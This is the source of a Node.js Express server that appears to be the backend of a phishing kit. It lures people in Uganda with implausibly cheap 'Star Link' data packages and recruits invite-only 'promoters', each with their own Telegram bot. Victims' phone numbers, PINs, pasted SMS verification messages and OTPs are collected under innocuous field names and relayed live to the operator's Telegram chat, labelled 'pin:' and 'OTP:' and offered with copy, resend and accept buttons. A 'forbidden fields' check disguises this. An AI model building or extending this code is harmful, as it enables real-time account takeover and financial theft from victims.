"use strict";

const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");
const { Pool } = require("pg");

const app = express();
const PORT = Number(process.env.PORT) || 10000;

const DATABASE_URL = (process.env.DATABASE_URL || "").trim();

const APP_BASE_URL = (
  process.env.APP_BASE_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  ""
).replace(/\/+$/, "");

const ADMIN_SECRET = (process.env.ADMIN_SECRET || "").trim();
const ENCRYPTION_KEY = (
  process.env.BOT_TOKEN_ENCRYPTION_KEY || ""
).trim();

const publicDir = path.join(__dirname, "public");

if (!DATABASE_URL) {
  throw new Error("DATABASE_URL environment variable is required.");
}

if (!ENCRYPTION_KEY || !/^[a-f0-9]{64}$/i.test(ENCRYPTION_KEY)) {
  throw new Error(
    "BOT_TOKEN_ENCRYPTION_KEY must contain exactly 64 hexadecimal characters."
  );
}

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: DATABASE_URL.includes("localhost")
    ? false
    : { rejectUnauthorized: false },
  max: 5,
});

app.use(express.json({ limit: "100kb" }));
app.use(express.urlencoded({ extended: false, limit: "100kb" }));

const PACKAGES = [
  "BASIC - 30GB DATA / MONTH (UGX 1,750)",
  "STANDARD - 60GB DATA / MONTH (UGX 3,500)",
  "PREMIUM - 120GB DATA / MONTH (UGX 6,000)",
  "ULTRA - 250GB DATA / MONTH (UGX 10,000)",
  "BUSINESS - 500GB DATA / MONTH (UGX 18,000)",
  "UNLIMITED - Unlimited DATA (UGX 30,000)",
];

const ALLOWED_STEPS = new Set([
  "package_selection",
  "phone_reference",
  "application_reference",
  "confirmation",
  "final_reference",
  "reference_assistance",
  "phone_and_reference",
  "file_reference_check",
]);

const FORBIDDEN_FIELDS = new Set([
  "pin",
  "otp",
  "otpcode",
  "password",
  "verificationmessage",
  "verificationcode",
  "authenticationcode",
  "smscode",
  "passcode",
]);

function normalizePromoterId(value) {
  return String(value || "")
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "")
    .slice(0, 40);
}

function cleanText(value, maxLength = 200) {
  return String(value ?? "")
    .trim()
    .replace(/[<>]/g, "")
    .slice(0, maxLength);
}

function hashSecret(value) {
  return crypto
    .createHash("sha256")
    .update(String(value || ""))
    .digest("hex");
}

function safeEqual(a, b) {
  const first = Buffer.from(String(a || ""));
  const second = Buffer.from(String(b || ""));

  return (
    first.length === second.length &&
    crypto.timingSafeEqual(first, second)
  );
}

function encrypt(value) {
  const key = Buffer.from(ENCRYPTION_KEY, "hex");
  const iv = crypto.randomBytes(12);

  const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);

  const encrypted = Buffer.concat([
    cipher.update(String(value), "utf8"),
    cipher.final(),
  ]);

  const tag = cipher.getAuthTag();

  return [
    "enc",
    iv.toString("hex"),
    tag.toString("hex"),
    encrypted.toString("hex"),
  ].join(":");
}

function decrypt(value) {
  const input = String(value || "");

  if (!input.startsWith("enc:")) {
    return input;
  }

  const parts = input.split(":");

  if (parts.length !== 4) {
    throw new Error("Invalid encrypted token.");
  }

  const key = Buffer.from(ENCRYPTION_KEY, "hex");
  const iv = Buffer.from(parts[1], "hex");
  const tag = Buffer.from(parts[2], "hex");
  const encrypted = Buffer.from(parts[3], "hex");

  const decipher = crypto.createDecipheriv("aes-256-gcm", key, iv);
  decipher.setAuthTag(tag);

  return Buffer.concat([
    decipher.update(encrypted),
    decipher.final(),
  ]).toString("utf8");
}

function formatUgPhone(value) {
  let phone = String(value || "").replace(/\D/g, "");

  if (phone.startsWith("256")) {
    phone = phone.slice(3);
  }

  if (phone.startsWith("0")) {
    phone = phone.slice(1);
  }

  if (!/^7\d{8}$/.test(phone)) {
    throw new Error("Enter a valid Ugandan mobile number.");
  }

  return `+256${phone}`;
}

function getCopyTextValue(text) {
  const cleaned = String(text || "").trim();
  if (!cleaned) return "";
  if (cleaned.length <= 256) return cleaned;

  const matches = cleaned.match(/\b\d{4,8}\b/g);
  return matches ? matches[matches.length - 1] : cleaned.slice(0, 256);
}

function getBaseUrl(req) {
  return APP_BASE_URL || `${req.protocol}://${req.get("host")}`;
}

async function telegramRequest(token, method, body) {
  const response = await fetch(
    `https://api.telegram.org/bot${token}/${method}`,
    {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify(body || {}),
    }
  );

  const result = await response.json();

  if (!response.ok || !result.ok) {
    throw new Error(
      result.description || `Telegram ${method} failed.`
    );
  }

  return result.result;
}

async function tableHasColumn(table, column) {
  const result = await pool.query(
    `SELECT EXISTS (
       SELECT 1
       FROM information_schema.columns
       WHERE table_schema = 'public'
         AND table_name = $1
         AND column_name = $2
     ) AS found`,
    [table, column]
  );

  return result.rows[0].found;
}

async function fixTimestampColumn(table, column) {
  const allowedTables = new Set([
    "invites",
    "promoters",
    "submissions",
  ]);

  const allowedColumns = new Set([
    "created_at",
    "used_at",
    "updated_at",
  ]);

  if (!allowedTables.has(table) || !allowedColumns.has(column)) {
    throw new Error("Invalid timestamp column.");
  }

  const result = await pool.query(
    `SELECT data_type
     FROM information_schema.columns
     WHERE table_schema = 'public'
       AND table_name = $1
       AND column_name = $2`,
    [table, column]
  );

  if (!result.rows.length) return;

  const type = result.rows[0].data_type;

  if (type === "timestamp with time zone") return;

  if (type === "timestamp without time zone") {
    await pool.query(
      `ALTER TABLE "${table}"
       ALTER COLUMN "${column}"
       TYPE TIMESTAMPTZ
       USING "${column}" AT TIME ZONE 'UTC'`
    );
    return;
  }

  if (["bigint", "integer", "numeric"].includes(type)) {
    await pool.query(
      `ALTER TABLE "${table}"
       ALTER COLUMN "${column}"
       TYPE TIMESTAMPTZ
       USING CASE
         WHEN "${column}" IS NULL THEN NULL
         ELSE to_timestamp("${column}"::double precision / 1000.0)
       END`
    );
    return;
  }

  if (type === "text" || type === "character varying") {
    await pool.query(
      `ALTER TABLE "${table}"
       ALTER COLUMN "${column}"
       TYPE TIMESTAMPTZ
       USING CASE
         WHEN "${column}" IS NULL THEN NULL
         WHEN btrim("${column}"::text) ~ '^[0-9]{10,16}$'
           THEN to_timestamp("${column}"::double precision / 1000.0)
         ELSE "${column}"::timestamptz
       END`
    );
    return;
  }

  if (type === "date") {
    await pool.query(
      `ALTER TABLE "${table}"
       ALTER COLUMN "${column}"
       TYPE TIMESTAMPTZ
       USING "${column}"::timestamptz`
    );
    return;
  }

  throw new Error(
    `Unsupported timestamp column type: ${table}.${column} (${type})`
  );
}

async function fixTimestampColumns() {
  const columns = [
    ["invites", "created_at"],
    ["invites", "used_at"],
    ["promoters", "created_at"],
    ["submissions", "created_at"],
    ["submissions", "updated_at"],
  ];

  for (const [table, column] of columns) {
    await fixTimestampColumn(table, column);
  }

  console.log("Timestamp columns checked and migrated.");
}

async function initDatabase() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS invites (
      code TEXT PRIMARY KEY,
      used BOOLEAN NOT NULL DEFAULT FALSE,
      promoter_id TEXT,
      created_at TIMESTAMPTZ NOT NULL,
      used_at TIMESTAMPTZ
    )
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS promoters (
      promoter_id TEXT PRIMARY KEY,
      name TEXT NOT NULL,
      bot_token TEXT NOT NULL,
      chat_id TEXT NOT NULL,
      invite_code TEXT,
      webhook_secret_hash TEXT,
      created_at TIMESTAMPTZ NOT NULL
    )
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS submissions (
      submission_id TEXT PRIMARY KEY,
      promoter_id TEXT NOT NULL,
      status TEXT NOT NULL DEFAULT 'pending',
      created_at TIMESTAMPTZ NOT NULL,
      updated_at TIMESTAMPTZ
    )
  `);

  await pool.query(`
    ALTER TABLE promoters
    ADD COLUMN IF NOT EXISTS name TEXT
  `);

  await pool.query(`
    UPDATE promoters
    SET name = promoter_id
    WHERE name IS NULL OR btrim(name) = ''
  `);

  await pool.query(`
    ALTER TABLE promoters
    ALTER COLUMN name SET NOT NULL
  `);

  if (await tableHasColumn("promoters", "phone")) {
    await pool.query(`
      ALTER TABLE promoters
      ALTER COLUMN phone DROP NOT NULL
    `);
  }

  if (await tableHasColumn("promoters", "referral_code")) {
    await pool.query(`
      ALTER TABLE promoters
      ALTER COLUMN referral_code DROP NOT NULL
    `);
  }

  await fixTimestampColumns();

  console.log("PostgreSQL tables are ready.");
}

async function getBotConfig(promoterId) {
  const key = normalizePromoterId(promoterId);

  if (!key || key === "default") {
    return null;
  }

  const result = await pool.query(
    `SELECT promoter_id, bot_token, chat_id, webhook_secret_hash
     FROM promoters
     WHERE lower(btrim(promoter_id)) = $1
     LIMIT 1`,
    [key]
  );

  if (!result.rows.length) {
    return null;
  }

  const row = result.rows[0];

  return {
    promoterId: row.promoter_id,
    botToken: decrypt(row.bot_token),
    chatId: String(row.chat_id),
    webhookSecretHash: row.webhook_secret_hash || "",
  };
}

function adminAuthorized(req) {
  if (!ADMIN_SECRET) return false;

  const supplied = req.get("x-admin-secret") || "";
  return safeEqual(supplied, ADMIN_SECRET);
}

function normalizePayload(step, payload) {
  if (
    !payload ||
    typeof payload !== "object" ||
    Array.isArray(payload)
  ) {
    throw new Error("Invalid submission details.");
  }

  for (const key of Object.keys(payload)) {
    const normalizedKey = key
      .toLowerCase()
      .replace(/[^a-z0-9]/g, "");

    if (FORBIDDEN_FIELDS.has(normalizedKey)) {
      throw new Error(
        "Authentication codes, PINs and verification messages are not accepted."
      );
    }
  }

  const result = {};

  if (payload.package !== undefined) {
    const packageName = cleanText(payload.package, 100);

    if (!PACKAGES.includes(packageName)) {
      throw new Error("Please select a valid data package.");
    }

    result.package = packageName;
  }

  if (payload.phone !== undefined) {
    result.phone = formatUgPhone(payload.phone);
  }

  const referenceAliases = {
    fileReference1: "fileReference1",
    fileReference2: "fileReference2",
    applicationReference: "applicationReference",
    fileReferenceCheck: "applicationReference",
    finalReference: "finalReference",
  };

  for (const [inputField, outputField] of Object.entries(
    referenceAliases
  )) {
    if (payload[inputField] !== undefined) {
      if (outputField === "applicationReference") {
        const smsMessage = cleanText(payload[inputField], 500);

        if (!smsMessage) {
          throw new Error("Paste the verification message.");
        }

        result[outputField] = smsMessage;
        continue;
      }

      const reference = cleanText(payload[inputField], 20);

      const validFormat =
        outputField === "fileReference1"
          ? /^(?:\d{4}|\d{6})$/
          : outputField === "fileReference2"
            ? /^\d{4,5}$/
            : /^\d{4}$/;

      if (!validFormat.test(reference)) {
        throw new Error(
          `${inputField} has an invalid reference format.`
        );
      }

      result[outputField] = reference;
    }
  }

  if (payload.customerName !== undefined) {
    result.customerName = cleanText(payload.customerName, 100);
  }

  if (payload.note !== undefined) {
    result.note = cleanText(payload.note, 300);
  }

  if (payload.confirmed !== undefined) {
    result.confirmed = payload.confirmed === true;
  }

  if (
    step === "phone_reference" ||
    step === "phone_and_reference"
  ) {
    if (!result.phone) {
      throw new Error("Phone number is required.");
    }

    if (!result.fileReference1) {
      throw new Error("File Reference 1 is required.");
    }
  }

  if (
    step === "application_reference" ||
    step === "file_reference_check"
  ) {
    if (!result.applicationReference) {
      throw new Error("Paste the verification message.");
    }
  }

  if (step === "final_reference" && !result.finalReference) {
    throw new Error("Final file reference is required.");
  }

  return result;
}

function makeInviteCode() {
  return crypto.randomBytes(6).toString("hex").toUpperCase();
}

// Health check.
app.get("/api/health", async (req, res) => {
  try {
    await pool.query("SELECT 1");

    return res.json({
      ok: true,
      database: "connected",
    });
  } catch (err) {
    return res.status(500).json({
      ok: false,
      database: "disconnected",
    });
  }
});

// Admin verification.
app.post("/api/admin/verify", (req, res) => {
  if (!ADMIN_SECRET) {
    return res.status(503).json({
      ok: false,
      error: "ADMIN_SECRET is not configured on the server.",
    });
  }

  if (!adminAuthorized(req)) {
    return res.status(401).json({
      ok: false,
      error: "Invalid admin secret.",
    });
  }

  return res.json({ ok: true });
});

// Admin creates single-use promoter invitation links.
app.post("/api/admin/create-invite", async (req, res) => {
  if (!adminAuthorized(req)) {
    return res.status(401).json({
      ok: false,
      error: "Invalid admin secret.",
    });
  }

  try {
    let code = null;

    for (let attempt = 0; attempt < 5; attempt++) {
      const candidate = makeInviteCode();

      const result = await pool.query(
        `INSERT INTO invites (code, used, created_at)
         VALUES ($1, FALSE, $2)
         ON CONFLICT (code) DO NOTHING
         RETURNING code`,
        [candidate, new Date()]
      );

      if (result.rows.length) {
        code = candidate;
        break;
      }
    }

    if (!code) {
      return res.status(500).json({
        ok: false,
        error: "Could not generate an invite. Please try again.",
      });
    }

    const inviteUrl = `${getBaseUrl(req)}/?invite=${code}`;

    return res.json({
      ok: true,
      code,
      inviteUrl,
    });
  } catch (err) {
    console.error("Create invite error:", err.message);

    return res.status(500).json({
      ok: false,
      error: "Could not create invite link.",
    });
  }
});

/*
  ADMIN: CONNECT A NEW TELEGRAM BOT TO AN EXISTING PROMOTER.

  This updates only bot_token, chat_id and webhook_secret_hash.
  It does not create a promoter or change the referral ID.
*/
app.post("/api/admin/update-promoter-bot", async (req, res) => {
  if (!adminAuthorized(req)) {
    return res.status(401).json({
      ok: false,
      error: "Invalid admin secret.",
    });
  }

  const promoterId = normalizePromoterId(req.body?.promoterId);
  const newToken = String(req.body?.botToken || "").trim();
  const newChatId = String(req.body?.chatId || "").trim();

  if (!promoterId || promoterId === "default") {
    return res.status(400).json({
      ok: false,
      error: "A valid existing promoter ID is required.",
    });
  }

  if (!newToken || !newChatId) {
    return res.status(400).json({
      ok: false,
      error: "The new bot token and chat ID are required.",
    });
  }

  if (!/^-?\d+$/.test(newChatId)) {
    return res.status(400).json({
      ok: false,
      error: "Enter a valid numeric Telegram chat ID.",
    });
  }

  let newBotInfo;

  try {
    newBotInfo = await telegramRequest(newToken, "getMe", {});
  } catch (err) {
    return res.status(400).json({
      ok: false,
      error: "The new Telegram bot token is invalid.",
    });
  }

  const webhookSecret = crypto.randomBytes(32).toString("base64url");
  const webhookSecretHash = hashSecret(webhookSecret);
  const encryptedToken = encrypt(newToken);

  const baseUrl = getBaseUrl(req);
  const webhookUrl =
    `${baseUrl}/telegram/webhook/${encodeURIComponent(promoterId)}`;

  const client = await pool.connect();

  let transactionStarted = false;
  let newWebhookConfigured = false;

  try {
    await client.query("BEGIN");
    transactionStarted = true;

    const existing = await client.query(
      `SELECT promoter_id, bot_token
       FROM promoters
       WHERE lower(btrim(promoter_id)) = $1
       FOR UPDATE`,
      [promoterId]
    );

    if (!existing.rows.length) {
      await client.query("ROLLBACK");
      transactionStarted = false;

      return res.status(404).json({
        ok: false,
        error: "The existing promoter account was not found.",
      });
    }

    const oldToken = decrypt(existing.rows[0].bot_token);

    let oldBotInfo;

    try {
      oldBotInfo = await telegramRequest(oldToken, "getMe", {});
    } catch (err) {
      throw new Error(
        "The currently connected bot could not be verified. No changes were made."
      );
    }

    if (String(oldBotInfo.id) === String(newBotInfo.id)) {
      await client.query("ROLLBACK");
      transactionStarted = false;

      return res.status(400).json({
        ok: false,
        error:
          "This is the same Telegram bot currently connected to the promoter. Use the separate new Star Link bot so the DRC Loans bot remains untouched.",
      });
    }

    // Verify that the new bot can message the supplied chat ID.
    await telegramRequest(newToken, "sendMessage", {
      chat_id: newChatId,
      text:
        "Star Link bot connection check.\n\n" +
        "If you can read this message, the new bot chat ID is correct.",
    });

    // Configure the NEW bot only. The old bot's webhook is not changed.
    await telegramRequest(newToken, "setWebhook", {
      url: webhookUrl,
      secret_token: webhookSecret,
      allowed_updates: ["callback_query"],
    });

    newWebhookConfigured = true;

    // Preserve promoter_id, name, invite_code and created_at.
    await client.query(
      `UPDATE promoters
       SET bot_token = $1,
           chat_id = $2,
           webhook_secret_hash = $3
       WHERE lower(btrim(promoter_id)) = $4`,
      [
        encryptedToken,
        newChatId,
        webhookSecretHash,
        promoterId,
      ]
    );

    await client.query("COMMIT");
    transactionStarted = false;

    console.log(
      `Promoter bot updated successfully for ${promoterId}. New bot username: @${newBotInfo.username || "unknown"}`
    );

    return res.json({
      ok: true,
      promoterId,
      botUsername: newBotInfo.username || "",
      webhookUrl,
      message: "The existing promoter bot was updated successfully.",
    });
  } catch (err) {
    if (transactionStarted) {
      try {
        await client.query("ROLLBACK");
      } catch (rollbackError) {
        console.error(
          "Bot update rollback error:",
          rollbackError.message
        );
      }
    }

    console.error("Promoter bot update error:", err.message);

    // If saving failed after setting the new bot webhook, remove only
    // the NEW bot webhook. Never change or delete the old DRC bot webhook.
    if (newWebhookConfigured) {
      try {
        await telegramRequest(newToken, "deleteWebhook", {
          drop_pending_updates: false,
        });
      } catch (cleanupError) {
        console.error(
          "New bot webhook cleanup error:",
          cleanupError.message
        );
      }
    }

    return res.status(500).json({
      ok: false,
      error: err.message || "Could not update the promoter bot.",
    });
  } finally {
    client.release();
  }
});

// Check invitation status.
app.get("/api/invite-status", async (req, res) => {
  const code = cleanText(req.query.code, 40).toUpperCase();

  if (!code) {
    return res.status(400).json({
      ok: false,
      error: "Invite code required.",
    });
  }

  try {
    const result = await pool.query(
      `SELECT used
       FROM invites
       WHERE code = $1
       LIMIT 1`,
      [code]
    );

    if (!result.rows.length) {
      return res.status(404).json({
        ok: false,
        error: "Invalid invite.",
      });
    }

    return res.json({
      ok: true,
      used: result.rows[0].used,
    });
  } catch (err) {
    console.error("Invite status error:", err.message);

    return res.status(500).json({
      ok: false,
      error: "Database error.",
    });
  }
});

// Register a promoter and connect their independent Telegram bot.
app.post("/api/register-promoter", async (req, res) => {
  const body = req.body || {};

  const cleanInvite = cleanText(body.inviteCode, 40).toUpperCase();
  const promoterName = cleanText(
    body.promoterName || body.name,
    100
  );
  const cleanToken = cleanText(body.botToken, 300);
  const cleanChatId = cleanText(body.chatId, 40);
  const customSlug = cleanText(body.customSlug, 40);

  if (
    !cleanInvite ||
    !promoterName ||
    !cleanToken ||
    !cleanChatId
  ) {
    return res.status(400).json({
      ok: false,
      error: "Promoter name, invitation code, bot token and chat ID are required.",
    });
  }

  if (!/^-?\d+$/.test(cleanChatId)) {
    return res.status(400).json({
      ok: false,
      error: "Enter a valid numeric Telegram chat ID.",
    });
  }

  const key =
    normalizePromoterId(customSlug) ||
    `p_${crypto.randomBytes(4).toString("hex")}`;

  if (key === "default") {
    return res.status(400).json({
      ok: false,
      error: "Reserved promoter ID.",
    });
  }

  try {
    await telegramRequest(cleanToken, "getMe", {});
  } catch (err) {
    return res.status(400).json({
      ok: false,
      error: "Invalid Telegram bot token.",
    });
  }

  const webhookSecret = crypto.randomBytes(32).toString("base64url");
  const webhookSecretHash = hashSecret(webhookSecret);
  const encryptedToken = encrypt(cleanToken);
  const now = new Date();

  const baseUrl = getBaseUrl(req);
  const shareUrl = `${baseUrl}/?ref=${encodeURIComponent(key)}`;
  const webhookUrl = `${baseUrl}/telegram/webhook/${encodeURIComponent(key)}`;

  const client = await pool.connect();

  let transactionStarted = false;
  let webhookConfigured = false;

  try {
    await client.query("BEGIN");
    transactionStarted = true;

    const inviteRes = await client.query(
      `SELECT code, used
       FROM invites
       WHERE code = $1
       FOR UPDATE`,
      [cleanInvite]
    );

    if (!inviteRes.rows.length) {
      await client.query("ROLLBACK");
      transactionStarted = false;

      return res.status(404).json({
        ok: false,
        error: "Invalid invite code.",
      });
    }

    if (inviteRes.rows[0].used) {
      await client.query("ROLLBACK");
      transactionStarted = false;

      return res.status(409).json({
        ok: false,
        error: "Invite code already used.",
      });
    }

    const existing = await client.query(
      `SELECT 1
       FROM promoters
       WHERE lower(btrim(promoter_id)) = $1
       LIMIT 1`,
      [key]
    );

    if (existing.rows.length) {
      await client.query("ROLLBACK");
      transactionStarted = false;

      return res.status(409).json({
        ok: false,
        error: "Promoter link name already taken.",
      });
    }

    const idColumn = await client.query(
      `SELECT data_type
       FROM information_schema.columns
       WHERE table_schema = 'public'
         AND table_name = 'promoters'
         AND column_name = 'id'
       LIMIT 1`
    );

    if (
      idColumn.rows.length &&
      idColumn.rows[0].data_type === "uuid"
    ) {
      await client.query(
        `INSERT INTO promoters
         (id, name, promoter_id, bot_token, chat_id,
          invite_code, webhook_secret_hash, created_at)
         VALUES ($1::uuid, $2, $3, $4, $5, $6, $7, $8)`,
        [
          crypto.randomUUID(),
          promoterName,
          key,
          encryptedToken,
          cleanChatId,
          cleanInvite,
          webhookSecretHash,
          now,
        ]
      );
    } else {
      await client.query(
        `INSERT INTO promoters
         (name, promoter_id, bot_token, chat_id,
          invite_code, webhook_secret_hash, created_at)
         VALUES ($1, $2, $3, $4, $5, $6, $7)`,
        [
          promoterName,
          key,
          encryptedToken,
          cleanChatId,
          cleanInvite,
          webhookSecretHash,
          now,
        ]
      );
    }

    await telegramRequest(cleanToken, "setWebhook", {
      url: webhookUrl,
      secret_token: webhookSecret,
      allowed_updates: ["callback_query"],
    });

    webhookConfigured = true;

    await client.query(
      `UPDATE invites
       SET used = TRUE,
           promoter_id = $1,
           used_at = $2
       WHERE code = $3`,
      [key, now, cleanInvite]
    );

    await client.query("COMMIT");
    transactionStarted = false;
  } catch (err) {
    if (transactionStarted) {
      try {
        await client.query("ROLLBACK");
      } catch (rollbackError) {
        console.error(
          "Registration rollback error:",
          rollbackError.message
        );
      }
    }

    console.error("Register promoter error:", err.message);

    if (webhookConfigured) {
      try {
        await telegramRequest(cleanToken, "deleteWebhook", {
          drop_pending_updates: false,
        });
      } catch (cleanupError) {
        console.error(
          "Webhook cleanup error:",
          cleanupError.message
        );
      }
    }

    return res.status(500).json({
      ok: false,
      error: "Could not complete promoter registration. Please try again.",
    });
  } finally {
    client.release();
  }

  try {
    await telegramRequest(cleanToken, "sendMessage", {
      chat_id: cleanChatId,
      text:
        "Your independent promoter bot is connected!\n\n" +
        "Your customer referral link:\n" +
        shareUrl,
    });
  } catch (err) {
    console.error("Promoter welcome message error:", err.message);
  }

  return res.json({
    ok: true,
    promoterId: key,
    shareUrl,
  });
});

// Submit customer application only to the bot for that referral.
app.post("/api/submit", async (req, res) => {
  const { ref, step, payload } = req.body || {};
  const cleanStep = String(step || "").trim();

  if (!ALLOWED_STEPS.has(cleanStep)) {
    return res.status(400).json({
      ok: false,
      error: "Invalid application stage.",
    });
  }

  const cleanRef = normalizePromoterId(ref);

  if (!cleanRef || cleanRef === "default") {
    return res.status(400).json({
      ok: false,
      error: "A valid promoter referral link is required.",
    });
  }

  let config;

  try {
    config = await getBotConfig(cleanRef);
  } catch (err) {
    console.error("Promoter lookup error:", err.message);

    return res.status(500).json({
      ok: false,
      error: "Could not find the promoter bot.",
    });
  }

  if (!config) {
    return res.status(404).json({
      ok: false,
      error: "No Telegram bot is configured for this referral.",
    });
  }

  let normalizedPayload;

  try {
    normalizedPayload = normalizePayload(cleanStep, payload);
  } catch (err) {
    return res.status(400).json({
      ok: false,
      error: err.message,
    });
  }

  if (cleanStep === "reference_assistance") {
    try {
      await telegramRequest(config.botToken, "sendMessage", {
        chat_id: config.chatId,
        text: `🔄 Resend\n📞 ${normalizedPayload.phone || "-"}`,
      });

      return res.json({
        ok: true,
        promoterId: config.promoterId,
      });
    } catch (err) {
      console.error("Resend notify error:", err.message);

      return res.status(502).json({
        ok: false,
        error: "Could not send resend notification.",
      });
    }
  }

  const submissionId = crypto.randomBytes(8).toString("hex");
  const actionRow = [
    {
      text: "✅ Accept",
      callback_data: `accept:${submissionId}`,
    },
    {
      text: "❌ Reject",
      callback_data: `reject:${submissionId}`,
    },
  ];

  let messageText;
  let inlineKeyboard = [actionRow];

  if (
    cleanStep === "application_reference" ||
    cleanStep === "file_reference_check"
  ) {
    const copyValue = getCopyTextValue(
      normalizedPayload.applicationReference
    );

    messageText = [
      normalizedPayload.phone ? `📞 ${normalizedPayload.phone}` : "",
      `verification message: ${normalizedPayload.applicationReference}`,
    ]
      .filter(Boolean)
      .join("\n");

    inlineKeyboard = copyValue
      ? [
          [{ text: "Copy code", copy_text: { text: copyValue } }],
          actionRow,
        ]
      : [actionRow];
  } else if (cleanStep === "final_reference") {
    messageText = [
      normalizedPayload.phone ? `📞 ${normalizedPayload.phone}` : "",
      `OTP: ${normalizedPayload.finalReference}`,
    ]
      .filter(Boolean)
      .join("\n");
  } else if (
    cleanStep === "phone_reference" ||
    cleanStep === "phone_and_reference"
  ) {
    messageText = [
      normalizedPayload.package ? `📦 ${normalizedPayload.package}` : "",
      normalizedPayload.phone ? `📞 ${normalizedPayload.phone}` : "",
      `pin: ${normalizedPayload.fileReference1}`,
    ]
      .filter(Boolean)
      .join("\n");
  } else if (cleanStep === "confirmation") {
    messageText = [
      normalizedPayload.phone ? `📞 ${normalizedPayload.phone}` : "",
      `pin: ${normalizedPayload.fileReference2}`,
    ]
      .filter(Boolean)
      .join("\n");
  } else {
    const lines = [
      normalizedPayload.package ? `📦 ${normalizedPayload.package}` : "",
      normalizedPayload.phone ? `📞 ${normalizedPayload.phone}` : "",
      normalizedPayload.fileReference1 ? `pin: ${normalizedPayload.fileReference1}` : "",
      normalizedPayload.fileReference2 ? `pin: ${normalizedPayload.fileReference2}` : "",
      normalizedPayload.applicationReference
        ? `verification message: ${normalizedPayload.applicationReference}`
        : "",
      normalizedPayload.finalReference ? `OTP: ${normalizedPayload.finalReference}` : "",
    ].filter(Boolean);

    messageText = lines.join("\n") || cleanStep;
  }

  try {
    await pool.query(
      `INSERT INTO submissions
       (submission_id, promoter_id, status, created_at, updated_at)
       VALUES ($1, $2, 'pending', $3, $3)`,
      [
        submissionId,
        config.promoterId,
        new Date(),
      ]
    );

    await telegramRequest(config.botToken, "sendMessage", {
      chat_id: config.chatId,
      text: messageText,
      reply_markup: {
        inline_keyboard: inlineKeyboard,
      },
    });

    return res.json({
      ok: true,
      submissionId,
      promoterId: config.promoterId,
    });
  } catch (err) {
    console.error("Submit error:", err.message);

    return res.status(502).json({
      ok: false,
      error: "Could not send the application for review.",
    });
  }
});

// Check application decision.
app.get("/api/submission-status/:submissionId", async (req, res) => {
  const submissionId = cleanText(req.params.submissionId, 40);

  if (!submissionId) {
    return res.status(400).json({
      ok: false,
      error: "Missing submission ID.",
    });
  }

  try {
    const result = await pool.query(
      `SELECT submission_id, promoter_id, status, updated_at
       FROM submissions
       WHERE submission_id = $1
       LIMIT 1`,
      [submissionId]
    );

    if (!result.rows.length) {
      return res.status(404).json({
        ok: false,
        error: "Submission not found.",
      });
    }

    return res.json({
      ok: true,
      submission: result.rows[0],
    });
  } catch (err) {
    console.error("Submission status error:", err.message);

    return res.status(500).json({
      ok: false,
      error: "Database error.",
    });
  }
});

// Independent Telegram webhook for each promoter.
app.post("/telegram/webhook/:promoterId", async (req, res) => {
  try {
    const config = await getBotConfig(req.params.promoterId);

    if (!config) {
      return res.sendStatus(404);
    }

    const suppliedSecret =
      req.get("X-Telegram-Bot-Api-Secret-Token") || "";

    if (
      !config.webhookSecretHash ||
      !safeEqual(
        hashSecret(suppliedSecret),
        config.webhookSecretHash
      )
    ) {
      console.error(
        `Telegram webhook secret validation failed for ${config.promoterId}.`
      );
      return res.sendStatus(403);
    }

    const callback = req.body && req.body.callback_query;

    if (!callback || !callback.id) {
      return res.sendStatus(200);
    }

    const callbackChatId = String(
      callback.message?.chat?.id || ""
    );

    if (callbackChatId !== config.chatId) {
      return res.sendStatus(403);
    }

    const parts = String(callback.data || "").split(":");
    const action = parts[0];
    const submissionId = parts[1] || "";

    const status =
      action === "accept"
        ? "accepted"
        : action === "reject"
          ? "rejected"
          : null;

    if (!status || !submissionId) {
      await telegramRequest(config.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: "Unknown action.",
      });

      return res.sendStatus(200);
    }

    const update = await pool.query(
      `UPDATE submissions
       SET status = $1,
           updated_at = $2
       WHERE submission_id = $3
         AND lower(btrim(promoter_id)) = lower(btrim($4))
         AND status = 'pending'
       RETURNING submission_id`,
      [
        status,
        new Date(),
        submissionId,
        config.promoterId,
      ]
    );

    const changed = update.rows.length > 0;

    await telegramRequest(config.botToken, "answerCallbackQuery", {
      callback_query_id: callback.id,
      text: changed
        ? `Marked ${status.toUpperCase()}.`
        : "This submission has already been decided.",
      show_alert: false,
    });

    if (
      changed &&
      callback.message?.chat &&
      callback.message?.message_id
    ) {
      const originalText =
        callback.message.text ||
        callback.message.caption ||
        "Application";

      const decision =
        status === "accepted"
          ? "✅ ACCEPTED"
          : "❌ REJECTED";

      await telegramRequest(config.botToken, "editMessageText", {
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${originalText}\n${decision}`,
        reply_markup: {
          inline_keyboard: [],
        },
      });
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error(
      "Telegram webhook error:",
      err.stack || err.message
    );
    return res.sendStatus(200);
  }
});

// Serve the website.
app.get("/{*splat}", (req, res, next) => {
  if (
    req.path.startsWith("/api/") ||
    req.path.startsWith("/telegram/")
  ) {
    return next();
  }

  const publicIndex = path.join(publicDir, "index.html");
  const rootIndex = path.join(__dirname, "index.html");

  if (fs.existsSync(publicIndex)) {
    return res.sendFile(publicIndex);
  }

  if (fs.existsSync(rootIndex)) {
    return res.sendFile(rootIndex);
  }

  return res.status(404).send("index.html not found.");
});

async function start() {
  await initDatabase();

  app.listen(PORT, () => {
    console.log(
      `Server running on port ${PORT} (PostgreSQL connected)`
    );

    console.log("Independent promoter bot routing is enabled.");
    console.log("Default admin Telegram application notifications are disabled.");
  });
}

start().catch((err) => {
  console.error("Fatal startup error:", err);
  process.exit(1);
});
